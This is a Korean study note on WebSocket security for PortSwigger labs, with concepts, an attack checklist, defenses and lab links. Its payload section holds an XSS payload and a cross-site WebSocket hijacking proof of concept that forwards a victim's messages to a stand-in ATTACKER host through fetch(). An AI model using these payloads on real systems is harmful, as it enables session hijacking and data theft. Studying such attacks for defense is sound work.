# WebSocket

- 원문 주제: WebSockets
- 공식 랩 목록: [LABS.md](../../LABS.md#websockets)

> 강의 내용을 옮기지 말고, 이해한 내용을 내 말로 정리하세요.
>
> 아래 내용은 직접 정리한 초안입니다. 랩을 풀면서 고치고 덧붙이세요.

## 핵심 개념

WebSocket은 양방향 지속 연결이다. HTTP와 같은 취약점(XSS, SQLi 등)이 메시지 내용에 그대로 나타날 수 있고, 핸드셰이크·origin 처리 결함은 CSWSH(Cross-Site WebSocket Hijacking)로 이어진다.

- 메시지 조작: 클라이언트가 보내는 WS 메시지를 가로채 변조 → 서버 측 취약점 공격
- CSWSH: 핸드셰이크가 쿠키로만 인증되고 origin 검증이 없으면, 공격자 페이지가 피해자 세션으로 WS를 연다

## 공격 흐름 / 체크리스트

1. Burp로 WebSocket 트래픽을 가로챈다(WebSockets history).
2. 메시지 내용을 변조해 XSS/SQLi 등 기존 취약점을 시험한다.
3. 핸드셰이크 요청을 본다: 인증이 쿠키뿐인지, `Origin` 검증이 있는지.
4. 없으면 공격 페이지에서 WS를 열어 피해자 세션으로 메시지를 주고받는다(CSWSH).

## 자주 쓰는 페이로드

```text
# WS 메시지에 XSS 삽입
{"message":"<img src=x onerror=alert(1)>"}

# CSWSH PoC (공격자 페이지)
<script>
var ws = new WebSocket('wss://VICTIM/chat');
ws.onopen = () => ws.send('READY');
ws.onmessage = e => fetch('https://ATTACKER/?d='+encodeURIComponent(e.data));
</script>
```

## 방어 방법

- 핸드셰이크에서 **Origin 헤더를 검증**하고, 쿠키 외 CSRF 토큰 등으로 인증한다.
- WS 메시지도 신뢰하지 않고 서버·클라이언트 양쪽에서 검증·인코딩한다.
- `wss://`(TLS)를 쓴다.

## 랩 풀이

풀이 노트는 이 폴더에 [템플릿](../_TEMPLATE.md)을 복사해서 만들고, 아래 '노트' 칸에 링크하세요.

| 상태 | 난이도 | 랩 | 노트 |
|:---:|---|---|---|
| ⬜ | 🟢 초급 | [WebSocket 메시지를 조작해 취약점 공격하기](https://portswigger.net/web-security/websockets/lab-manipulating-messages-to-exploit-vulnerabilities) |[풀이](01-manipulating-messages-to-exploit-vulnerabilities.md) |
| ⬜ | 🟡 중급 | [WebSocket 핸드셰이크를 조작해 취약점 공격하기](https://portswigger.net/web-security/websockets/lab-manipulating-handshake-to-exploit-vulnerabilities) |[풀이](02-manipulating-handshake-to-exploit-vulnerabilities.md) |

## 참고

- [PortSwigger — WebSockets](https://portswigger.net/web-security/websockets)
